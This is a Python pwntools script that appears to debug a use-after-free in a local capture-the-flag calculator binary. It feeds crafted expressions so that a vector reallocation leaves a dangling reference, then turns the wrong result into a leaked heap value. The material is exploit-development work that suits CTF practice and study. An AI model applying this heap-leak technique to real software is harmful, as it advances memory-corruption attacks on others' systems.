#!/usr/bin/env python3
"""
Debug UAF at cap=128 - test if chunk is corrupted
"""
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode() if isinstance(expr, str) else expr)
    line = p.recvline()
    if b'Result = ' in line:
        result = line.split(b'Result = ')[1].strip()
        try:
            return int(result.decode())
        except:
            return result.decode()
    return None

def to_unsigned_128(val):
    if val < 0:
        return val + (1 << 128)
    return val

def main():
    # Test locally with output
    p = process('./calc/chall')

    # Try simpler UAF first - at lower cap
    # Cap=4 -> freed chunk is 64 bytes (tcache)
    # Cap=8 -> freed chunk is 128 bytes (tcache)
    # Cap=16 -> freed chunk is 256 bytes (tcache)
    # Cap=32 -> freed chunk is 512 bytes (tcache, max is ~1024)

    log.info("=== Testing UAF at cap=4 ===")
    send_expr(p, "99")  # index 0, cap=1->2? depends
    # Actually, first entry: cap=1
    # "99" at index 0, size=1, cap=1

    # Add 2 more to get to cap=4
    send_expr(p, "100")  # cap 1->2
    send_expr(p, "101")  # index 2, cap 2->4
    send_expr(p, "102")  # index 3, size=4, cap=4

    # Now trigger UAF: "A+B+99" where A+B is new compound
    # - main: getMemo("A+B+99") -> adds at 4, cap 4->8
    # NO - main triggers realloc before evalAtom

    # Need size=3, cap=4 so main's getMemo doesn't realloc
    # Then evalAtom's getMemo for left triggers realloc

    log.info("Testing: size=3, cap=4")
    p.close()

    # Fresh start
    p = process('./calc/chall')

    send_expr(p, "99")  # index 0, cap 1
    send_expr(p, "100") # index 1, cap 1->2
    send_expr(p, "101") # index 2, cap 2->4
    # size=3, cap=4

    # "200+300+99":
    # - main: getMemo("200+300+99") -> adds at 3, size=4, cap=4 (no realloc)
    # - evalAtom:
    #   - getMemo("99") -> 0, ref = &memo_vec[0]
    #   - getMemo("200+300") -> adds at 4, cap 4->8 (REALLOC!)
    #   - ref dangling at old cap=4 chunk (64 bytes)

    r = send_expr(p, "200+300+99")
    expected = 200 + 300 + 99  # = 599
    log.info(f"'200+300+99' -> {r}")
    log.info(f"Expected: {expected}")

    if r != expected:
        log.success("UAF triggered!")
        leaked = to_unsigned_128(r - 500)  # 200+300
        log.info(f"Leaked: {hex(leaked)}")
        low = leaked & ((1 << 64) - 1)
        high = (leaked >> 64) & ((1 << 64) - 1)
        log.info(f"Low 64: {hex(low)}")
        log.info(f"High 64: {hex(high)}")

    p.close()

if __name__ == '__main__':
    main()
